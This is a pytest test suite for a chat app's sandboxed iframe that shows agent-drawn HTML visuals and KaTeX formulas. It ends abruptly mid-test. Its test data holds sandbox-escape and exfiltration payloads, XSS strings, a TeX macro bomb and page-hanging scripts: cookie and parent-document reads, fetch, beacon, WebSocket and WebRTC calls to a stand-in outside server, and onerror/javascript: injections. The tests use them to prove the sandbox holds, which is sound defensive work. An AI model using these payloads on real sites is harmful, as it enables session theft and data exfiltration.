"""HX-63: what an agent draws is shown in a frame that reaches nothing; formulas are drawn, prices are not."""

from __future__ import annotations

import base64
import hashlib
import http.server
import re
import shutil
import socket
import sys
from pathlib import Path
from threading import Thread

import pytest
from fastapi.testclient import TestClient
from markdown_it import MarkdownIt

from baton import agent_chat, chat_claude, chat_visuals, maths, own_settings, worker_requests
from baton.config import Settings
from baton.web import create_app
from test_agents_phase2 import FAKE_CLAUDE
from test_chat_layout_browser import chat_site, chromium, pytestmark as browser_only, server  # noqa: F401
from test_hx25_composer_menu import _start, huo  # noqa: F401
from test_learn_pages import EXAMPLE, PART1

STATIC = Path(__file__).parents[1] / "baton/static"
PNG = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==")


def visual(html, title="Prueba", kind="html"):
    return f"```{kind} visual {title}\n{html}\n```"


# ------------------------------------------------------------------ the server's side
def test_katex_is_the_published_one():
    said = (STATIC.parents[1] / "docs/dependencies.md").read_text(encoding="utf-8")
    listed = dict(re.findall(r"\| `(katex-[\d.]+\.min\.\w+)` .*`([0-9a-f]{64})` \|", said))
    assert sorted(listed) == sorted(p.name for p in STATIC.glob("katex-*.min.*")) and len(listed) == 2
    for name, digest in listed.items():
        assert hashlib.sha256((STATIC / name).read_bytes().replace(b"\r\n", b"\n")).hexdigest() == digest
        assert name in (STATIC / "maths.js").read_text(encoding="utf-8")
    letters = sorted((STATIC / "fonts").glob("KaTeX_*.woff2"))
    css = (STATIC / next(n for n in listed if n.endswith(".css"))).read_text(encoding="utf-8")
    assert {p.name for p in letters} == set(re.findall(r"KaTeX_[\w-]+\.woff2", css))
    assert hashlib.sha256(b"".join(p.read_bytes() for p in letters)).hexdigest() in said
    assert (STATIC / "katex-LICENSE.txt").read_text(encoding="utf-8").startswith("The MIT License")


def test_the_wall_lets_nothing_out_and_says_nothing_of_huo(tmp_path):
    client = TestClient(create_app(Settings(data_dir=tmp_path, lang="en", self_update=False)))
    answer = client.get("/visual-frame")
    policy = dict(part.strip().partition(" ")[::2] for part in answer.headers["content-security-policy"].split(";"))
    assert answer.status_code == 200 and answer.headers["x-frame-options"] == "SAMEORIGIN"
    assert policy["default-src"] == policy["form-action"] == policy["base-uri"] == "'none'" and policy["sandbox"] == "allow-scripts"
    assert policy["script-src"] == policy["style-src"] == "'unsafe-inline'" and policy["frame-ancestors"] == "'self'"
    assert not {"connect-src", "frame-src", "child-src", "worker-src"} & set(policy) and "http" not in str(policy)
    assert "csrf" not in answer.text and "/static/" not in answer.text and "allow-same-origin" not in answer.text
    locked = TestClient(create_app(Settings(data_dir=tmp_path / "b", lang="en", self_update=False, access_key="k" * 20)))
    assert locked.get("/visual-frame", follow_redirects=False).status_code in (302, 303, 401)


def test_every_agent_is_told_until_he_turns_it_off(huo, monkeypatch):  # noqa: F811
    app, client, headers = huo
    chats, told = app.state.agent_chats, []
    request = agent_chat.AcpClient.request
    monkeypatch.setattr(agent_chat.AcpClient, "request", lambda self, name, params=None, *a, **k: (
        told.append((params or {}).get("developerInstructions")) if name == "thread/start" else None, request(self, name, params, *a, **k))[1])
    real = chat_claude.claude_chat_command
    chats.claude_command = None

    def command(*args, **kwargs):
        cmd = real(*args, **{**kwargs, "binary": "claude"})
        told.append(cmd[cmd.index("--append-system-prompt") + 1])
        return [sys.executable, str(FAKE_CLAUDE), "--model", "m"]
    monkeypatch.setattr(chat_claude, "claude_chat_command", command)

    given = lambda agent: client.get("/api/workbench/context", params={"agent": agent, "folder": "scratch"}).json()["pieces"][-1]["text"]  # noqa: E731
    assert len(chat_visuals.HINT) < 620 and own_settings.SETTINGS["chat_visuals"].default is True
    for agent in ("claude-code", "codex"):
        _start(huo, agent)
        assert told[-1].endswith(chat_visuals.HINT) and worker_requests.CHAT_HINT in told[-1]
        assert given(agent).endswith(chat_visuals.HINT)
    assert '"off": false' in client.get("/chat?agent=claude-code").text

    assert client.post("/machines/own", data={"key": "chat_visuals", "csrf": "no"}).status_code == 403
    assert 'id="own-chat_visuals"' in client.get("/settings").text
    client.post("/machines/own", data={"key": "chat_visuals", "csrf": headers["X-Baton-CSRF"]})      # an empty box is off
    assert own_settings.get(app.state.ctx.settings.data_dir, "chat_visuals") is False
    for agent in ("claude-code", "codex"):
        _start(huo, agent)
        assert "huo-visuals" not in told[-1] + given(agent) and worker_requests.CHAT_HINT in told[-1]
    assert chats.get(_start(huo, "codex")).hint == worker_requests.CHAT_HINT
    assert '"off": true' in client.get("/chat?agent=claude-code").text


# ------------------------------------------------------------------ what is a formula
YES = {
    "La masa $m$ y $E = mc^2$.": ["m", "E = mc^2"],
    r"con \(q_i - p_i\) y $\eta=10^{-3}$, vale": ["q_i - p_i", r"\eta=10^{-3}"],
    "$5 y $10, pero $x^2$ sí": ["x^2"],
    "($a, b$) o $f(x)$; $2n$, $42$ y $n - 1$.": ["a, b", "f(x)", "2n", "42", "n - 1"],
    "**negrita $a_1 * b_1$ y $a_2 * b_2$**": ["a_1 * b_1", "a_2 * b_2"],
    r"en medio $$\int_0^1 x\,dx$$ de la frase": [r"\int_0^1 x\,dx"],
    r"$\text{si no hay } x$": [r"\text{si no hay } x"],
    r"cuesta \$5 y $x_1$": ["x_1"],
    r"$P(A \mid B) = \$3$": [r"P(A \mid B) = \$3"],
}
NO = ["$5 y $10", "entre 5$ y 10$", "US$20 o US$30.", "$5/$6 y $20k–$30k", "R$5 y R$10", "$HOME/bin:$PATH", "echo $HOME y $USER.", "$FOO_BAR$", "$PATH$",
      "$5, y 10$", "$5/kg y 10$", "$1.5B–$2B ($3)", "un $ suelto", "$ x $", "$$", "PID $$ y $$ otra vez", r"C:\(x86)\algo", r"\[ \] por hacer", r"\[x\] hecho",
      r"\(mira esto\)", "https://x.example/?$a$=1", "$env:USERPROFILE y $env:TEMP", "`$x^2$`", r"\$x^2\$", "$x^2", "$HOME_DIR/$OTRO_DIR"]
BLOCKS = {
    "$$\n\\sum_i x_i\n$$": r"\sum_i x_i", "\\[\nx = 1\n\\]": "x = 1", "$$ x^2 $$": "x^2", r"\[ a = b \]": "a = b",
    "Antes\n$$\na\n\nb\n$$\ndespués": "a\n\nb",
}


def _tex(html):
    from html import unescape
    return [unescape(t) for t in re.findall(r'<huo-math tex="([^"]*)"', html)]


def test_the_server_tells_a_formula_from_a_price():
    md = maths.enable(MarkdownIt("commonmark", {"html": False}).enable("table"))
    for text, tex in YES.items():
        assert _tex(md.render(text)) == tex, text
    for text in NO:
        assert "<huo-math" not in md.render(text), text
    for text, tex in BLOCKS.items():
        html = md.render(text)
        assert _tex(html) == [tex] and " display>" in html, text
    assert "<strong>" in md.render("**negrita $a_1 * b_1$ y $a_2 * b_2$**") and "$5" in md.render(r"cuesta \$5 y $x_1$")
    # What it was written with stays in it, as text.
    assert '<huo-math tex="a&lt;b_1">$a&lt;b_1$</huo-math>' in md.render("$a<b_1$")
    assert "<huo-math" not in md.render("$$\n" + "x\n" * 80 + "$$") and "<huo-math" not in md.render("    $$ x^2 $$")
    listed = md.render("- uno\n\n  $$\n  x^2\n  $$\n- dos")
    assert _tex(listed) == ["x^2"] and listed.count("<li>") == 2


# ------------------------------------------------------------------ the page
def _open(browser, base, history, *answers, width=1280, theme="light", ready=None, agent="codex"):
    tid = history.create_thread(agent=agent, model="gpt-6.2-astra", effort="low", folder_key="scratch", title="Visuales")["id"]
    history.append_message(tid, "user", "Dibújalo")
    for text in answers:
        history.append_message(tid, "assistant", text)
    phone = width < 500
    context = browser.new_context(viewport={"width": width, "height": 860}, has_touch=phone, is_mobile=phone, color_scheme=theme, accept_downloads=True)
    context.grant_permissions(["clipboard-read", "clipboard-write"])
    page = context.new_page()
    page.set_default_timeout(10000)
    page.seen, page.faults = [], []
    page.on("request", lambda r: page.seen.append(r.url))
    page.on("pageerror", lambda e: page.faults.append(str(e)))
    if ready:
        page.add_init_script(ready)
    page.goto(f"{base}/chat?agent={agent}&thread={tid}")
    return context, page


def _inner(at):
    return at.frame_locator("iframe").frame_locator("iframe")


BARS = """<style>i{display:block;height:var(--alto,60px);background:var(--chart-1)}</style><h2>Semana</h2><i></i>
<script>document.querySelector("h2").textContent += " " + [1, 2, 3].length; document.body.append(getComputedStyle(document.documentElement).colorScheme)</script>"""


@browser_only
@pytest.mark.parametrize("width", [1280, 390])
def test_a_visual_is_drawn_where_it_was_written(chromium, server, width):  # noqa: F811
    browser, expect = chromium
    drawing = visual('<svg viewBox="0 0 40 10"><text y="9">Hola</text></svg>', "Un dibujo", "svg")
    text = f"Mira:\n\n{visual(BARS, 'Por semana')}\n\nY así se escribe:\n\n```html\n<h2>solo código</h2>\n```\n\n{drawing}"
    context, page = _open(browser, *server, text, width=width)
    try:
        drawn = page.locator(".code-block[data-visual]")
        expect(page.locator(".code-block.is-drawn[data-visual]")).to_have_count(2)
        expect(page.locator(".code-block:not(.is-drawn)")).to_have_count(1)         # what it only shows him stays code
        one = drawn.first
        expect(_inner(one).locator("h2")).to_have_text("Semana 3")
        expect(_inner(drawn.last).locator("text")).to_have_text("Hola")
        frame = one.locator(".visual-stage > iframe")
        expect(one.locator(".visual-stage")).not_to_have_class(re.compile("is-coming"))
        # As tall as what it holds, with nothing left to scroll inside.
        assert 100 < frame.bounding_box()["height"] < 180 and frame.get_attribute("sandbox") == "allow-scripts" and frame.get_attribute("title") == "Por semana"
        expect(one.locator("pre")).to_be_hidden()
        tools = one.get_by_role("group", name="Por semana")
        if width > 500:
            tools.get_by_role("button", name="Copiar su código").click()
            assert page.evaluate("navigator.clipboard.readText()").replace("\r", "") == BARS
        else:
            assert min(b.bounding_box()["height"] for b in tools.locator("button:visible").all()) >= 44
        with page.expect_download() as got:
            tools.get_by_role("button", name="Descargar").click()
        kept = Path(got.value.path()).read_text(encoding="utf-8")
        assert got.value.suggested_filename == "Por semana.html" and BARS in kept and "default-src 'none'" in kept and "--chart-1:#" in kept

        # Its code, and back.
        tools.get_by_role("button", name="Ver su código").click()
        expect(one.locator("pre")).to_be_visible()
        expect(one.locator("iframe")).to_have_count(0)
        expect(page.get_by_role("button", name="Verlo dibujado")).to_be_focused()
        page.keyboard.press("Enter")
        expect(_inner(one).locator("h2")).to_have_text("Semana 3")
        # The new frame can have text before the chat applies its height.
        # On a phone that last scroll can move the toolbar out from under the pointer.
        expect(one.locator(".visual-stage")).not_to_have_class(re.compile("is-coming"))

        # Large: Escape closes it from the page and from inside the frame.
        for inside in (False, True):
            tools.get_by_role("button", name="Pantalla completa").click()
            full = page.get_by_role("dialog", name="Por semana")
            expect(_inner(full).locator("h2")).to_be_visible()
            if inside:
                full.get_by_role("button", name="Más grande").click()
                full.get_by_role("button", name="125 %").click()
                expect(full.get_by_role("button", name="100 %")).to_be_visible()
                _inner(full).locator("h2").click()
            page.keyboard.press("Escape")
            expect(full).to_have_count(0)
            expect(tools.get_by_role("button", name="Pantalla completa")).to_be_focused()

        # The panel has it too, and his theme reaches the ones that are open.
        tools.get_by_role("button", name="Abrir en el panel lateral").click()
        aside = page.locator("[data-workbench] .wb-surface:not([hidden])")
        expect(_inner(aside).locator("h2")).to_have_text("Semana 3")
        look = "getComputedStyle(document.documentElement)"
        before = _inner(aside).locator("html").evaluate(f"() => {look}.backgroundColor + {look}.colorScheme")
        page.evaluate("document.documentElement.setAttribute('data-theme', 'dark')")
        for _ in range(40):
            now = _inner(aside).locator("html").evaluate(f"() => {look}.backgroundColor + {look}.colorScheme")
            if now != before:
                break
            page.wait_for_timeout(50)
        assert before.endswith("light") and now.endswith("dark") and now[:12] != before[:12]
        assert page.evaluate("document.documentElement.scrollWidth <= document.documentElement.clientWidth") and page.faults == []
    finally:
        context.close()


@pytest.fixture
def outside():
    """Somebody else's server: whatever it hears, a visual got out. A plain socket for what is not HTTP."""
    heard = []

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            heard.append(self.path)
            self.send_response(200)
            self.end_headers()
        do_POST = do_GET

        def log_message(self, *args):
            pass
    web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    Thread(target=web.serve_forever, daemon=True).start()
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp.bind(("127.0.0.1", 0))
    udp.settimeout(.2)
    alive = [True]

    def listen():
        while alive[0]:
            try:
                udp.recvfrom(4000)
                heard.append("udp")
            except OSError:
                continue
    ear = Thread(target=listen, daemon=True)
    ear.start()
    yield f"127.0.0.1:{web.server_address[1]}", udp.getsockname()[1], heard
    alive[0] = False
    ear.join()
    udp.close()
    web.shutdown()
    web.server_close()


REPORT = "const say = (k, v) => { const p = document.createElement('p'); p.id = k; p.textContent = String(v); document.body.append(p); };"


@browser_only
def test_nothing_in_a_visual_gets_out_or_reaches_huo(chromium, server, outside):  # noqa: F811
    browser, expect = chromium
    there, udp, heard = outside
    http_, base = f"http://{there}", server[0]
    call = f"new RTCPeerConnection({{iceServers:[{{urls:'stun:127.0.0.1:{udp}'}}]}})"
    attacks = {
        "Mira": f"""<p id=ok>ok</p><script>{REPORT}
            const get = (k, f) => {{ try {{ say(k, f()); }} catch (e) {{ say(k, e.name); }} }};
            get("cookie", () => document.cookie); get("local", () => localStorage.length); get("parent", () => parent.document.title);
            get("top", () => top.document.title); get("outer", () => parent.location.href); get("up", () => {{ parent.location = "{http_}/up"; return "went"; }});
            get("toploc", () => {{ top.location.href = "{http_}/top"; return "went"; }}); get("open", () => window.open("{http_}/open"));
            get("rtc", () => typeof RTCPeerConnection + typeof webkitRTCPeerConnection);
            fetch("{base}/api/tasks").then(() => say("api", "read"), () => say("api", "blocked"));
            fetch("{http_}/fetch").then(() => say("fetch", "read"), () => say("fetch", "blocked"));
            navigator.sendBeacon("{http_}/beacon", "x"); try {{ new WebSocket("ws://{there}/ws") }} catch {{}} new Image().src = "{http_}/image";
            import("{http_}/module").catch(() => 0); try {{ new Worker("{http_}/worker") }} catch {{}}
        </script>""",
        "Etiquetas": f"""<p id=ok>ok</p><img src="{http_}/img"><link rel=stylesheet href="{http_}/css"><link rel=preconnect href="{http_}"><link rel=prefetch href="{http_}/pre">
            <style>@import url({http_}/imp); p {{ background: url({http_}/bg) }} @font-face {{ font-family: x; src: url({http_}/font) }} body {{ font-family: x }}</style>
            <script src="{http_}/js"></script><video src="{http_}/video" autoplay></video><object data="{http_}/obj"></object><embed src="{http_}/emb"><base href="{http_}/">
            <svg><image href="{http_}/svg"/><use href="{http_}/use#a"/></svg><form action="{http_}/form" id=f><input name=a value=1></form><script>f.submit()</script>""",
        "Se va": f"<p id=ok>ok</p><script>setTimeout(() => {{ location.href = '{http_}/away' }}, 300)</script>",
        "Se refresca": f"<meta http-equiv=refresh content='0;url={http_}/refresh'><p id=ok>ok</p>",
        "Marcos": f"""<p id=ok>ok</p><iframe srcdoc="<script>{call}.createDataChannel('x')</script>"></iframe><iframe src="{http_}/frame"></iframe>
            <div id=h><template shadowrootmode=closed><iframe srcdoc="<script>top.postMessage('closed', '*')</script>"></iframe></template></div>
            <script>{REPORT} const root = document.createElement("div").attachShadow({{mode: "closed"}}); document.body.append(root.host);
            root.innerHTML = '<iframe srcdoc="<script>top.postMessage(1, \\'*\\')<' + '/script>"></iframe>';
            setTimeout(() => say("left", document.querySelectorAll("iframe").length + root.querySelectorAll("iframe").length + window.length), 400)</script>""",
        "Miente": """<p id=ok>ok</p><script>setTimeout(() => ["javascript:top.owned=1", "data:text/html,x", "/settings"].forEach((link, i) =>
            setTimeout(() => parent.postMessage({huo: {link}}, "*"), i * 120)), 200)</script>""",
        "Enlace": f"<p id=ok>ok</p><a id=a href='{http_}/link' target=_top>ir</a><a id=b href='javascript:top.owned=1'>js</a><script>document.getElementById('a').click()</script>",
    }
    context, page = _open(browser, *server, "\n\n".join(visual(html, title) for title, html in attacks.items()), theme="dark",
                          ready="window.shouted = []; addEventListener('message', e => { if (e.data === 'closed' || e.data === 1) shouted.push(e.data) })")
    try:
        box = {title: page.locator(f'.code-block[data-visual="{title}"]') for title in attacks}
        for one in box.values():
            one.scroll_into_view_if_needed()
            page.wait_for_timeout(900)
        page.evaluate("document.cookie = 'mine=1'")
        said = {}
        box["Mira"].scroll_into_view_if_needed()
        expect(_inner(box["Mira"]).locator("#fetch")).to_have_text("blocked")
        for p in _inner(box["Mira"]).locator("p").all():
            said[p.get_attribute("id")] = p.inner_text()
        assert {said[k] for k in ("cookie", "local", "parent", "top", "outer", "up", "toploc")} == {"SecurityError"}, said
        assert said["open"] == "null" and said["rtc"] == "undefinedundefined" and said["api"] == "blocked"
        expect(_inner(box["Marcos"]).locator("#left")).to_have_text("0")
        # The one that asked for something says of what, and one that left its page is closed and shown as code.
        expect(box["Etiquetas"].locator(".visual-note")).to_contain_text(there)
        for title in ("Se va", "Se refresca"):
            box[title].scroll_into_view_if_needed()
            expect(box[title].locator(".visual-note")).to_contain_text("Dejó de responder")
            expect(box[title].locator("pre")).to_be_visible()
        # What it says of itself is not believed: only the address of a page of the web becomes a link.
        box["Miente"].scroll_into_view_if_needed()
        page.wait_for_timeout(900)
        assert box["Miente"].locator(".visual-note a").count() == 0
        # A link is not followed: he sees where it goes, and opens it himself. A script cannot press it.
        link = box["Enlace"]
        link.scroll_into_view_if_needed()
        expect(link.locator(".visual-note")).to_be_hidden()
        _inner(link).locator("#b").click()
        _inner(link).locator("#a").click()
        open_ = link.locator(".visual-note a")
        assert open_.get_attribute("href") == f"{http_}/link" and open_.get_attribute("rel") == "noopener noreferrer" and there in link.locator(".visual-note").inner_text()
        assert heard == []
        assert page.url.startswith(base) and page.evaluate("[window.owned ?? null, shouted.length, document.querySelectorAll('[data-text]').length]") == [None, 0, 1]
    finally:
        context.close()


@browser_only
def test_its_height_is_its_content_with_a_limit(chromium, server):  # noqa: F811
    browser, expect = chromium
    lie = "<script>for (const m of [{huo: {height: 1e9}}, {huo: {height: -5}}, {huo: {height: '900'}}, {height: 9}, {inside: {height: 9}}, null, {ready: true}, {loaded: 2}]) parent.postMessage(m, '*');" \
          "top.postMessage({inside: {height: 3000}, ready: true}, '*')</script>"
    context, page = _open(browser, *server, "\n\n".join((
        visual("<div style='height:9000px'>alto</div>", "Enorme"), visual("<p>corto</p>" + lie, "Miente"),
        visual("<style>body{min-height:100vh}</style><p>crece</p>", "Persigue"),
        visual("<p id=p>baila</p><script>let n = 0; addEventListener('resize', () => { document.body.style.height = (++n % 2 ? 100 : 400) + 'px' }); document.body.style.height = '300px'</script>", "Baila"),
        visual("<button onclick=\"this.nextElementSibling.style.height='500px'\">más</button><div style='height:40px'></div>", "Se abre"),
        visual("<script>setInterval(() => { for (let i = 0; i < 500; i++) top.postMessage(i, '*') }, 5)</script><p>grita</p>", "Grita"))))
    tall = lambda name: page.locator(f'[data-visual="{name}"] .visual-stage').bounding_box()["height"]  # noqa: E731
    try:
        for name, least, most in (("Enorme", 4000, 4001), ("Miente", 40, 4001), ("Persigue", 40, 700), ("Baila", 100, 460), ("Se abre", 60, 140)):
            one = page.locator(f'[data-visual="{name}"]')
            one.scroll_into_view_if_needed()
            expect(one.locator(".visual-stage")).not_to_have_class(re.compile("is-coming"))
            page.wait_for_timeout(700)
            assert least <= tall(name) <= most, (name, tall(name))
            before = tall(name)
            page.wait_for_timeout(300)
            assert tall(name) == before, name                      # and it stays
        _inner(page.locator('[data-visual="Se abre"]')).locator("button").click()
        page.wait_for_function("document.querySelector('[data-visual=\"Se abre\"] .visual-stage').offsetHeight > 500")
        loud = page.locator('[data-visual="Grita"]')
        loud.scroll_into_view_if_needed()
        expect(loud.locator(".visual-note")).to_contain_text("Dejó de responder")
        assert page.evaluate("document.documentElement.scrollWidth <= document.documentElement.clientWidth")
    finally:
        context.close()


@browser_only
def test_one_that_never_ends_is_closed_and_waits_after_a_reload(chromium, server):  # noqa: F811
    _browser, expect = chromium
    # With each site in its own process, as Chrome and Edge do on a computer.
    browser = _browser.browser_type.launch(args=["--site-per-process"])
    never = visual("<p>va a parar</p><script>setTimeout(() => { while (true) {} }, 700)</script>", "Bucle")
    context, page = _open(browser, *server, f"{visual('<p>bien</p>', 'Bien')}\n\n{never}", ready="window.ticks = 0; setInterval(() => ticks++, 50)")
    try:
        one = page.locator('[data-visual="Bucle"]')
        one.scroll_into_view_if_needed()
        expect(_inner(one).locator("p")).to_be_visible()
        keys = page.evaluate("JSON.parse(sessionStorage.getItem('huo-visual-busy'))")
        assert keys
        page.wait_for_timeout(1500)
        before = page.evaluate("ticks")
        page.locator("[data-text]").fill("sigo escribiendo")
        page.wait_for_timeout(600)
        assert page.evaluate("ticks") - before > 5                 # Huo goes on
        expect(one.locator(".visual-note")).to_contain_text("Dejó de responder", timeout=15000)
        expect(one.locator("pre")).to_be_visible()
        # Once the browser has ended the hung process: ten seconds on Windows. Before, it was drawn in there and never seen.
        expect(_inner(page.locator('[data-visual="Bien"]')).locator("p")).to_have_text("bien", timeout=40_000)
        # On a phone it would have stopped the page: what was open then waits for him the next time.
        page.add_init_script(f"sessionStorage.setItem('huo-visual-busy', JSON.stringify({keys}))")
        page.reload()
        expect(one.locator(".visual-note")).to_contain_text("se paró con este abierto")
        expect(page.locator(".visual-stage iframe")).to_have_count(0)
        page.locator('[data-visual="Bien"]').get_by_role("button", name="Dibujarlo").click()
        expect(_inner(page.locator('[data-visual="Bien"]')).locator("p")).to_have_text("bien")
    finally:
        context.close()
        browser.close()


@browser_only
def test_one_out_of_sight_does_not_hold_the_hung_one(chromium, server):  # noqa: F811
    _browser, expect = chromium
    browser = _browser.browser_type.launch(args=["--site-per-process"])
    never = visual("<button onclick='setTimeout(() => { while (true) {} }, 200)'>cuelga</button>", "Bucle")
    context, page = _open(browser, *server, f"{visual('<p>lejos</p>', 'Lejos')}\n\n" + "Un párrafo.\n\n" * 120 + f"{visual('<p>bien</p>', 'Bien')}\n\n{never}")
    try:
        far, near, one = (page.locator(f'[data-visual="{name}"]') for name in ("Lejos", "Bien", "Bucle"))
        far.scroll_into_view_if_needed()
        expect(_inner(far).locator("p")).to_have_text("lejos")
        one.scroll_into_view_if_needed()
        expect(_inner(near).locator("p")).to_have_text("bien")
        _inner(one).locator("button").click()
        expect(one.locator(".visual-note")).to_contain_text("Dejó de responder")
        expect(_inner(near).locator("p")).to_have_text("bien", timeout=40_000)
        far.scroll_into_view_if_needed()
        expect(_inner(far).locator("p")).to_have_text("lejos")
    finally:
        context.close()
        browser.close()


@browser_only
def test_what_grows_as_he_goes_up_does_not_take_him_back_down(chromium, server):  # noqa: F811
    browser, _expect = chromium
    context, page = _open(browser, *server, "Un párrafo.\n\n" * 120)
    try:
        page.wait_for_function("(() => { const s = document.querySelector('[data-chat-scroll]'); return s.scrollTop > 300 && s.scrollHeight - s.scrollTop - s.clientHeight < 2; })()")
        # HX-103: the browser tells of a scroll a moment later, and what grew in that moment put him at the end again.
        at = page.evaluate("""() => { const s = document.querySelector('[data-chat-scroll]'); s.scrollTop = 0; document.dispatchEvent(new Event('huo:grew'));
            return new Promise(done => requestAnimationFrame(() => requestAnimationFrame(() => done(s.scrollTop)))); }""")
        assert at == 0
    finally:
        context.close()


@browser_only
def test_out_of_sight_it_waits(chromium, server):  # noqa: F811
    browser, expect = chromium
    count = "<p id=p>0</p><style>@keyframes g{to{opacity:.5}} p{animation:g 1s infinite}</style><script>let n = 0; setInterval(() => { p.textContent = ++n }, 40); (function f() { p.dataset.f = +(p.dataset.f || 0) + 1; requestAnimationFrame(f) })()</script>"
    context, page = _open(browser, *server, visual(count, "Cuenta") + "\n\n" + "Un párrafo.\n\n" * 120)
    try:
        one, scroll = page.locator('[data-visual="Cuenta"]'), "document.querySelector('[data-chat-scroll]')"
        page.evaluate(f"{scroll}.scrollTop = 0")
        p = _inner(one).locator("#p")
        expect(p).not_to_have_text("0")                 # it counts already
        page.evaluate(f"{scroll}.scrollTop = {scroll}.scrollHeight")
        page.wait_for_timeout(500)
        frame = page.frames[-1]
        read = lambda: frame.evaluate("[p.textContent, p.dataset.f, getComputedStyle(p).animationPlayState]")  # noqa: E731
        before = read()
        page.wait_for_timeout(500)
        assert read() == before and before[2] == "paused" and int(before[0]) > 0
        page.evaluate(f"{scroll}.scrollTop = 0")
        page.wait_for_timeout(500)
        after = read()
        assert int(after[0]) > int(before[0]) and int(after[1]) > int(before[1]) and after[2] == "running"
    finally:
        context.close()


@browser_only
def test_while_it_is_written_and_when_it_cannot_be(chromium, server):  # noqa: F811
    browser, expect = chromium
    context, page = _open(browser, *server, "\n\n".join((
        visual("<script>noEsta()</script>", "Roto"), visual("<p>algo</p><script>noEsta()</script>", "Medio roto"), "```html visual Cortado\n<p>hola")))
    try:
        note = lambda name: page.locator(f'[data-visual="{name}"] > .visual-note')  # noqa: E731
        page.locator('[data-visual="Roto"]').scroll_into_view_if_needed()
        expect(note("Roto")).to_contain_text("Su script ha fallado: ReferenceError: noEsta is not defined")
        expect(page.locator('[data-visual="Roto"] pre')).to_be_visible()
        page.locator('[data-visual="Medio roto"]').scroll_into_view_if_needed()
        expect(note("Medio roto")).to_contain_text("noEsta")
        expect(_inner(page.locator('[data-visual="Medio roto"]')).locator("p")).to_have_text("algo")
        expect(note("Cortado")).to_contain_text("se cortó")
        assert page.locator('[data-visual="Cortado"]').get_by_role("button", name="Dibujarlo").count() == 0

        # The answer grows: a quiet place that counts, then the drawing, and it is not drawn again by what comes after.
        page.evaluate("""() => { const body = document.createElement('div'); body.className = 'msg-body'; body.id = 'vivo';
            document.querySelector('.msg-assistant').after(body); window.grow = (text, live) => BatonChat.drawMd(body, text, live); }""")
        live = page.locator("#vivo")
        page.evaluate("grow('```html visual Largo\\n' + 'x'.repeat(200001) + '\\n```', true)")
        expect(live.locator(".visual-note")).to_contain_text("Demasiado largo para dibujarlo aquí (195 KB)")
        live.scroll_into_view_if_needed()
        page.evaluate("grow('Va:\\n\\n```html visual Poco a poco\\n<p>uno</p>\\n<p>', true)")
        expect(live.locator(".visual-wait")).to_have_text("Poco a pocoEscribiéndose · 2 líneas")
        page.evaluate("grow('Va:\\n\\n```html visual Poco a poco\\n<p>uno</p>\\n<p>dos</p>\\n```', true)")
        expect(_inner(live).locator("p").last).to_have_text("dos")
        live.locator(".visual-stage > iframe").evaluate("f => { f.mine = true }")
        page.evaluate("grow('Va:\\n\\n```html visual Poco a poco\\n<p>uno</p>\\n<p>dos</p>\\n```\\n\\nY sigue con $x^2$', false)")
        expect(live.locator("huo-math")).to_have_count(1)
        assert live.locator(".visual-stage > iframe").evaluate("f => f.mine") is True and page.faults[2:] == []
    finally:
        context.close()


@browser_only
def test_the_page_finds_the_same_formulas_and_keeps_their_text(chromium, server):  # noqa: F811
    browser, expect = chromium
    text = "La fórmula $E = mc^2$ cuesta $5 y $10.\n\n$$\n\\frac{a}{b}\n$$\n\n| a | b |\n| --- | --- |\n| $x_1$ | \\(y\\) |\n\nMal: $\\noexiste{x}$"
    context, page = _open(browser, *server, text)
    try:
        around = "text => HuoMaths.around(text, t => t)"
        for said, tex in YES.items():
            assert _tex(page.evaluate(around, said)) == tex, said
        for said in NO:
            if "`" not in said:
                assert "<huo-math" not in page.evaluate(around, said), said
            assert page.evaluate("t => !BatonChat.md(t).includes('huo-math')", said), said
        for said, tex in BLOCKS.items():
            assert _tex(page.evaluate("t => BatonChat.md(t)", said)) == [tex], said
        assert "<img" not in page.evaluate("BatonChat.md('$x_1<img src=x onerror=alert(1)>$')")
        # In the words of a picture, a link or a path, a formula is text: a mark there would close the attribute.
        for said in ("![a $x=1 onerror=owned=1 src=y$](a.png)", "![a](<a) $x_1 onerror=owned=1$ b.png>)", "[a](<b) $x_1 onmouseover=owned=1$ c>)",
                     "[$x_1$ a](<b) $x_1 onmouseover=owned=1$ c>)", "[a $x=1 onclick=owned=1$](https://a.es/$x_1$)", "https://a.es/$x_1 onclick=owned=1$"):
            got = page.evaluate("""said => { const box = document.createElement('div'); box.innerHTML = BatonChat.md(said);
                return [...box.querySelectorAll('*')].flatMap(one => [...one.attributes].filter(a => /^on/.test(a.name) || one.localName !== 'huo-math' && a.value.includes('huo-math')
                    || /[\uE000\uE001]|%EE%80/.test(a.value)).map(a => one.localName + ' ' + a.name + '=' + a.value)); }""", said)
            assert got == [], said

        body = page.locator(".msg-assistant .msg-body")
        expect(body.locator("huo-math .katex")).to_have_count(4)
        assert body.locator("math").count() == 4 and body.locator("huo-math[display] .katex-display").count() == 1
        expect(body.locator("huo-math").last).to_have_text("$\\noexiste{x}$")      # not one it knows: as it was written
        # Read, found, copied and quoted as it was written.
        assert body.evaluate("b => b.querySelector('p').textContent") == "La fórmula $E = mc^2$ cuesta $5 y $10."
        said = body.locator("p").first.evaluate("p => { getSelection().selectAllChildren(p); return String(getSelection()) }")
        assert " ".join(said.split()) == "La fórmula $E = mc^2$ cuesta $5 y $10."
        page.locator(".msg-assistant [data-msg-copy]").click()
        assert page.evaluate("navigator.clipboard.readText()").replace("\r", "") == text
        assert sum("katex-" in url and url.split("?")[0].endswith(".js") for url in page.seen) == 1 and page.faults == []
        # A bomb ends, and an endless rule has a limit.
        assert page.evaluate("""async () => { const p = document.createElement('p'), at = performance.now(); document.querySelector('.msg-body').append(p);
            p.innerHTML = '<huo-math tex="\\\\def\\\\a{\\\\a\\\\a}\\\\a">bomba</huo-math><huo-math tex="\\\\rule{9999em}{9999em}">regla</huo-math><huo-math tex="\\\\href{javascript:alert(1)}{x}">href</huo-math>';
            return performance.now() - at < 1500 && !p.children[0].shadowRoot && !p.children[2].shadowRoot?.querySelector('a') && p.children[1].getBoundingClientRect().height < 1000; }""")
    finally:
        context.close()
    context, page = _open(browser, *server, "Cuesta $5 y $10.")
    try:
        expect(page.locator(".msg-assistant .msg-body")).to_contain_text("$10")
        page.wait_for_timeout(400)
